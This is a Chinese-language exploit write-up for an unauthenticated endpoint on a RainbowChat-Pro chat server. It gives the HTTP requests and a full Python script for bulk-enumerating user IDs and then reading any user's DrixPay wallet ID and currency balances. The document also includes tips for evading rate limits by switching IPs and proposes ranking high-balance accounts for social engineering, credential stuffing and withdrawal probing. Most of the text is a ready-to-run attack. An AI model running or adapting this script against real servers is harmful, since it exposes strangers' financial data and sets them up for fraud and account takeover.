# RainbowChat /rainbowchat-pro/rest_post 未授权查询任意用户 DrixPay 钱包余额

## 前置条件
- 能直连目标 IM 域名的 443（本机/容器有代理时必须 bypass：curl `--noproxy '*'`，requests 传 `proxies={"http":None,"https":None}`）
- 无需任何账号、Cookie、Token、Referer；`Content-Type: application/json`
- 外层固定字段：`processorId` / `jobDispatchId` / `actionId` / `newData` / `oldData`
- **`newData` 是「JSON 对象的文本字符串」**（例 `"{\"im_uid\":\"405057\"}"`），不是嵌套对象、不是裸 uid。传错形态是最常见的失败点。
- 需要一个目标 im_uid；可由同一入口匿名批量拿（见下方第 1 步）

## 端点
```
POST https://<TARGET>/rainbowchat-pro/rest_post
```

## 第 1 步：匿名批量取 im_uid（processor 1008 / job 3 / action 23）
```http
POST /rainbowchat-pro/rest_post HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"processorId":1008,"jobDispatchId":3,"actionId":23,"newData":"{\"local_uid\":\"906754996731641857\",\"sex_condition\":\"-1\",\"online_condition\":\"-1\"}","oldData":""}
```
实测（脱敏）：
```json
HTTP 200
{"success":true,"returnValue":"[{\"user_uid\":\"405057\",\"user_mail\":\"<masked>@qq.com\",...},{...}]"}
```
> 该步的完整用法（含 actionId=8 精确回读、actionId=7 明文邮箱好友名单）已入库为
> `rainbowchat-rest-post-unauth-userinfo-dispatch`，此处只作为 uid 来源。

## 第 2 步：查任意用户的 DrixPay 钱包余额（processor 1018 / job 27 / action 22）
`im_uid` 填**别人**的 uid，无需与被查用户有任何关系：
```http
POST /rainbowchat-pro/rest_post HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"processorId":1018,"jobDispatchId":27,"actionId":22,"newData":"{\"im_uid\":\"405057\"}","oldData":""}
```
实测回显：
```json
HTTP 200
{"success":true,"returnValue":"{\"code\": 0, \"message\": \"ok\", \"data\": {\"user_uuid\": \"a2320e96-****-****-****-c7c6be733994\", \"usdt_amount\": \"0E-18\", \"usd_amount\": \"0E-18\", \"hkd_amount\": \"0.001600000000000000\", \"tet_amount\": \"0E-18\"}}"}
```
- `user_uuid`：该用户的 DrixPay 钱包主键（后续查流水/提现接口的入参）
- 四币种余额：`usdt_amount` / `usd_amount` / `hkd_amount` / `tet_amount`，为十进制定点字符串（`0E-18` 即 0）

## 负控 / 自证（确认真的进了这个 Java 分支）
同一三元组，`newData` 置空串：
```http
{"processorId":1018,"jobDispatchId":27,"actionId":22,"newData":"","oldData":""}
```
实测返回 NPE 栈：
```
java.lang.NullPointerException
  at ...RedPacketProcessor.queryDrixPayUserBalance(RedPacketProcessor.java:108)
```
栈帧点出分支名，说明匿名请求确实被分发到红包模块的钱包查询方法，而不是命中缓存、网关页或误判的 SPA 回落。
注意：同 processor 下 `jobDispatchId=27 / actionId=8` 是另一个分支，不要混用。
> 判负控时以「空 newData → 业务错误/NPE 栈」而不是「空 newData → 200 空 data」为参照；若空传就是 200 空 data，先怀疑三元组写错或落到了别的处理器。

## 复现脚本
```python
#!/usr/bin/env python3
# RainbowChat /rainbowchat-pro/rest_post 未授权查他人 DrixPay 钱包余额
import json, sys, time, requests
requests.packages.urllib3.disable_warnings()

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET>").rstrip("/")
URL = BASE + "/rainbowchat-pro/rest_post"
HDR = {"Content-Type": "application/json", "User-Agent": "okhttp/3.12.0"}
PROXIES = {"http": None, "https": None}   # 有代理环境必须 bypass


def call(processor, job, action, new_data_obj):
    body = {
        "processorId": processor,
        "jobDispatchId": job,
        "actionId": action,
        # newData 必须是「JSON 文本字符串」，不是 dict
        "newData": json.dumps(new_data_obj, ensure_ascii=False) if new_data_obj is not None else "",
        "oldData": "",
    }
    r = requests.post(URL, headers=HDR, data=json.dumps(body),
                      timeout=15, verify=False, proxies=PROXIES)
    print(f"[*] {processor}/{job}/{action} -> HTTP {r.status_code} / {len(r.content)}B")
    j = r.json()
    rv = j.get("returnValue")
    if isinstance(rv, str):
        try:
            rv = json.loads(rv)
        except Exception:
            pass
    return j, rv


def enum_uids():
    j, rv = call(1008, 3, 23, {"local_uid": "906754996731641857",
                               "sex_condition": "-1", "online_condition": "-1"})
    rows = rv if isinstance(rv, list) else ([rv] if rv else [])
    uids = [u.get("user_uid") for u in rows if isinstance(u, dict) and u.get("user_uid")]
    print(f"[+] uid 样本 {len(uids)} 个: {uids[:10]}")
    return uids


def balance(im_uid):
    j, rv = call(1018, 27, 22, {"im_uid": str(im_uid)})
    if not isinstance(rv, dict) or rv.get("code") != 0:
        print(f"[-] {im_uid}: 未取到 data，检查三元组 / newData 形态")
        return None
    d = rv.get("data") or {}
    print(f"[+] im_uid={im_uid} wallet={d.get('user_uuid')} "
          f"USDT={d.get('usdt_amount')} USD={d.get('usd_amount')} "
          f"HKD={d.get('hkd_amount')} TET={d.get('tet_amount')}")
    return d


def negative_control():
    j, rv = call(1018, 27, 22, None)
    print("[*] 负控（空 newData）:", json.dumps(rv, ensure_ascii=False)[:200] if rv else j)


if __name__ == "__main__":
    negative_control()
    targets = [sys.argv[2]] if len(sys.argv) > 2 else enum_uids()
    for uid in targets:
        balance(uid)
        time.sleep(2)          # 低频，避免频控/超时
```

## 判据（同时满足才写实锤）
1. 零凭证 POST 返回 `HTTP 200` + 外层 `success:true`；
2. `returnValue` 二次解析后 `code == 0`，`data` 含 `user_uuid` 与四个 `*_amount` 字段之一；
3. 换一个 im_uid 能取到**不同的** `user_uuid`/余额，证明不是单条固定回显；
4. 空 newData 负控落到 `RedPacketProcessor.queryDrixPayUserBalance()` 的 NPE 栈，证明分支可达且无鉴权。

## 失败时的常见原因
- `newData` 传成 dict 或直接传裸 uid → 不进分支，返回空/业务错误；必须是 JSON 文本字符串；
- 外层 `success` 为 true 但 `returnValue` 是空串或 `code != 0` → 三元组错（processor/job/action 任一错位都会落到别的业务分支）；
- `Content-Type` 不是 `application/json` → 4xx/空响应；
- 走了本地代理 → 返回的是代理/网关页（必须 `--noproxy '*'` / `proxies=None`）；
- im_uid 不存在或不是 IM 侧 uid（如误用钱包 user_uuid 去查） → 空 data；
- 连打触发超时/限流（实测同族接口第二次可 20s 0 字节）→ 拉大间隔（>=2s）、退避或换 IP，别当接口不存在；
- 三元组随部署/版本变化，换目标先用真实客户端抓包或反编译恢复，不要硬套本目标数值。

## 泄露面与影响
- 任一 IM 用户 → DrixPay 钱包 `user_uuid` + `usdt/usd/hkd/tet` 四币种余额；
- 与其他匿名分支串起来可做：批量 uid（1008/3/23）→ 逐个查余额（1018/27/22）→ 按余额筛选高价值账号，用于后续社工/撞库/提现逻辑探测；
- 属纯读取、幂等、无副作用，适合作为「有会话前后的差异化自证」和横向资产测绘的判定入口。
